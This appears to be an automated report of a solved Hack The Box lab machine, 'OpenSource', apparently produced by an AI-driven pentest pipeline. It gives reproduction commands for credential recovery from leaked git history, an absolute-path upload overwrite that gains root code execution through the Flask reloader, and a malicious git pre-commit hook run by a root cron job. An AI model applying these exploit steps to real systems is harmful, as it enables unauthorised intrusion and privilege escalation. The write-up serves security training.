# OpenSource (HTB machine 471)

- **Difficulty** 50 (Easy), Linux
- **Started** 2026-11-27T15:30:20Z, IP `10.129.227.140`
- **ArTeX task** 144
- **User flag** `5866095a72cde047adf039e8cae216b8` — accepted
- **Root flag** `7f7e87d3054f5f20b79555e3528f16f8` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 94 blobs referencing `10.129.227.140`.
- ArTeX task `144`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Public source.zip + .git history leaks dev01 credentials; reused on Gitea to dump dev01's SSH private key (finding #294, `credential_exposure`)
  - **high** — upcloud upload filename not sanitized -> arbitrary file write as root in web container, code execution via Flask debug reloader (finding #295, `arbitrary_file_write`)
  - **high** — Root-run git-sync commits in dev01-owned /home/dev01 repo -> pre-commit hook executes as root (finding #296, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: Detail (finding #294)
- http://10.129.227.140/download: Unauthenticated GET; serves app/static/source.zip (2,489,147 B) with the full .git directory (finding #294)
- Git history of the upcloud app: commits ee9d9f1 → 2c67a52; artifact app/.vscode/settings.json (blob 5975e3f) (finding #294)
- Credential dev01:<password omitted>: Leaked in a76f8f7, deleted from tree in be4da71; works on Gitea and is the proxy password for dev01@10.10.10.128:5187 (finding #294)
- Gitea 1.16.6, 172.17.0.1:3000 (host opensource.htb:3000): Form login with the leaked pair; private repo dev01/home-backup readable, write/admin permissions granted (finding #294)
- dev01/home-backup (branch main): Contains .ssh/id_rsa, .ssh/id_rsa.pub, .ssh/authorized_keys (archive 5,846 B, 9 entries) (finding #294)
- 10.129.227.140:22 (OpenSSH): Account dev01 (uid/gid 1000); publickey-only auth; key gives shell (finding #294)
- Asset: HTB "OpenSource" web app, http://10.129.227.140:80 (published port; container 172.17.0.3:80, hostname f734934ed825). (finding #295)
- Endpoint/parameter: POST /upcloud, multipart field file, in particular the filename attribute. (Deployed code is the /upcloud variant of upload_file() from commit a76f8f7; the same handler in the public branch is mapped at /.) (finding #295)
- Vulnerable code path: app/app/views.py → app/app/utils.py:get_file_name(). (finding #295)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #294 (high, `credential_exposure`) — Public source.zip + .git history leaks dev01 credentials; reused on Gitea to dump dev01's SSH private key**
- **Attack path:** GET http://10.129.227.140/download returns a 2,489,147-byte source.zip that contains the entire application source tree including the .git directory. In commit a76f8f7 ("updated") the file app/.vscode/settings.json was committed with a plaintext proxy credential: Commit be4da71 ("added gitignore") deleted that file from the working tree, so it is invisible on disk today — but it is still fully recoverable from the shipped .git history. The leaked pair dev01:<password omitted> authenticates to the internal Gitea 1.16.6 instance (http://172.17.0.1:3000), which hosts the private repository dev01/home-backup; its archive contains .ssh/id_rsa, which logs in as dev01 on host SSH and reads …
- **Reproduction / commands:** (1) Download the exposed source archive and confirm the response: curl -s --noproxy '*' -D- -o source.zip http://10.129.227.140/download Expect 200 OK, Content-Type: application/zip, Content-Length: 2489147. (2) Extract and confirm .git is shipped: unzip -q source.zip -d src && ls -la src/.git (3) Show the leaking commit and the secret: <redacted> --git-dir=src/.git show a76f8f7 -- app/.vscode/settings.json → "http.proxy": "http://dev01:<password omitted>@10.10.10.128:5187/". (4) Prove the secret survives deletion from HEAD: git --git-dir=src/.git show HEAD:app/.vscode/settings.json # fatal: does not exist in 'HEAD' git --git-dir=src/.git log --all --oneline -S'Soulless_Developer' # a76f8f7 updated / be4da71 added gitignore

**Finding #295 (high, `arbitrary_file_write`) — upcloud upload filename not sanitized -> arbitrary file write as root in web container, code execution via Flask debug reloader**
- **Attack path:** The POST /upcloud upload handler on http://10.129.227.140/ writes the client-supplied multipart filename into os.path.join(os.getcwd(), "public", "uploads", get_file_name(f.filename)) without sanitising absolute paths (get_file_name() only strips ../), so an attacker can write any file anywhere the process can write — as root in the app container (172.17.0.3, Alpine, hostname f734934ed825). Because the container runs with FLASK_DEBUG=1 and Werkzeug's auto-reloader (WERKZEUG_RUN_MAIN=true), overwriting the imported module /app/app/utils.py gets re-imported ~3 s later and executes attacker Python as uid=0.
- **Reproduction / commands:** (1) Confirm the upload endpoint and that a normal upload round-trips: echo "HELLO-$(date +%s)" > t.txt curl --noproxy '*' -F 'file=@t.txt;filename=t.txt' http://10.129.227.140/upcloud # 200 success.html curl --noproxy '*' http://10.129.227.140/uploads/t.txt # HELLO-<ts> (2) Prove the filename is not sanitised: supply an absolute path and read it back from the web root: curl --noproxy '*' -o /dev/null -w '%{http_code}\n' \ curl --noproxy '*' http://10.129.227.140/uploads/abs_test.txt # HELLO-<ts> The absolute name bypasses the … (3) Write a payload over the imported module app/utils.py; it must keep the original helper names so the running app keeps importing successfully: cat > utils_payload.py <<'PYEOF' def _recon(): try: o = _os.popen("id; echo ---; pwd; echo ---ENV; env; echo ---PROC; ps … (4) Deliver it as utils.py and wait for the Flask/Werkzeug reloader (~3 s): curl --noproxy '*' -o /dev/null -w 'upload:%{http_code}\n' \ curl --noproxy '*' http://10.129.227.140/uploads/out.txt Output starts with uid=0(root) gid=0(root) ..., confirming code execution as …

**Finding #296 (high, `privilege_escalation`) — Root-run git-sync commits in dev01-owned /home/dev01 repo -> pre-commit hook executes as root**
- **Attack path:** /usr/local/bin/git-sync is a root-owned backup helper that is executed periodically by root and runs cd /home/dev01/; git add .; git commit; git push origin main inside the dev01-owned repository /home/dev01. Because dev01 owns .git/ and can write .git/hooks/, an unprivileged dev01 user can drop a pre-commit/post-commit hook that Git will execute as root on the next automated sync, escalating from a dev01 shell to full uid=0 code execution.
- **Reproduction / commands:** (1) Log in as dev01 (e.g. with the leaked RSA key from the Gitea home-backup archive) and confirm you cannot read root-only paths: # ls: cannot open directory '/root': Permission denied (2) Confirm the root-owned sync script and that the hooks directory is writable: ls -la /usr/local/bin/git-sync # -rwxr-xr-x 1 root root 239 ... ls -ld ~/.git ~/.git/hooks # dev01 dev01 ... drwxrwxr-x (3) Drop the malicious hook, make it executable, and touch a file so the working tree is dirty: cat > ~/.git/hooks/pre-commit <<'EOF' #!/bin/bash cp /root/root.txt /tmp/root_flag 2>/tmp/root_err chmod 644 /tmp/root_flag 2>/dev/null ls -la /root > /tmp/root_ls 2>&1; chmod … (4) Wait for the periodic root sync to fire (observed within ~1 minute; a new commit Backup for <date> appears in ~/.git/logs/HEAD). Then read the hook's output: cat /tmp/root_id # uid=0(root) gid=0(root) groups=0(root) ls -la /tmp/root_flag # -rw-r--r-- 1 root root 33 ... …

### Privilege escalation

- **Finding #294 (high) — Public source.zip + .git history leaks dev01 credentials; reused on Gitea to dump dev01's SSH private key:** GET http://10.129.227.140/download returns a 2,489,147-byte source.zip that contains the entire application source tree including the .git directory. In commit a76f8f7 ("updated") the file app/.vscode/settings.json was committed with a plaintext proxy credential: Commit be4da71 ("added gitignore") deleted that file from the working tree, so it is invisible on disk today — but it is still fully recoverable from the shipped .git history. The leaked pair dev01:<password …
- **Finding #295 (high) — upcloud upload filename not sanitized -> arbitrary file write as root in web container, code execution via Flask debug reloader:** The POST /upcloud upload handler on http://10.129.227.140/ writes the client-supplied multipart filename into os.path.join(os.getcwd(), "public", "uploads", get_file_name(f.filename)) without sanitising absolute paths (get_file_name() only strips ../), so an attacker can write any file anywhere the process can write — as root in the app container (172.17.0.3, Alpine, hostname f734934ed825). Because the container runs with FLASK_DEBUG=1 and Werkzeug's auto-reloader …
- **Finding #296 (high) — Root-run git-sync commits in dev01-owned /home/dev01 repo -> pre-commit hook executes as root:** /usr/local/bin/git-sync is a root-owned backup helper that is executed periodically by root and runs cd /home/dev01/; git add .; git commit; git push origin main inside the dev01-owned repository /home/dev01. Because dev01 owns .git/ and can write .git/hooks/, an unprivileged dev01 user can drop a pre-commit/post-commit hook that Git will execute as root on the next automated sync, escalating from a dev01 shell to full uid=0 code execution.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 471).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=144` has status `done`, completed `2026-11-27T15:42:17.459978+00:00`.
- Findings recorded for this task: 3 (finding IDs #294, #295, #296).
- Measured impact recorded in finding reports: #294: Measured live on 2026-11-27 (all counts from the executed commands below): 1 of 1 tested endpoint (/download) served the archive: HTTP 200, Content-Length: 2489147, Content-Disposition: inline; filename=source.zip, containing 40+ .git/objects/ entries. 5 commits exist in the … | #295: 1 of 1 absolute-filename upload succeeded in writing outside public/uploads: filename=/app/public/uploads/abs_test.txt → HTTP 200, and GET /uploads/abs_test.txt returned the uploaded marker (HELLO-1795793749). 1 of 1 attempt to overwrite /app/app/utils.py → HTTP 200, and within …

### Source references

- Queue entry: `notes/queue.json` (id 471, slug `opensource-471`, state `solved`, retired `true`).
- Task record: `data/tasks/144/` (173 files; task name `HTB OpenSource (10.129.227.140)`).
- Local ARTEX task DB findings: #294, #295, #296.
- Captured transcripts: `data/transcripts/conv-295.jsonl`, `data/transcripts/conv-296.jsonl`, `data/transcripts/conv-297.jsonl`, `data/transcripts/exp144-planner.jsonl`, `data/transcripts/exp144-worker-i1852.jsonl`, `data/transcripts/exp144-worker-i1860.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 94 blobs referencing `10.129.227.140`.
- Historical ARTEX run log: `.work/logs/box-471.log` (main checkout).
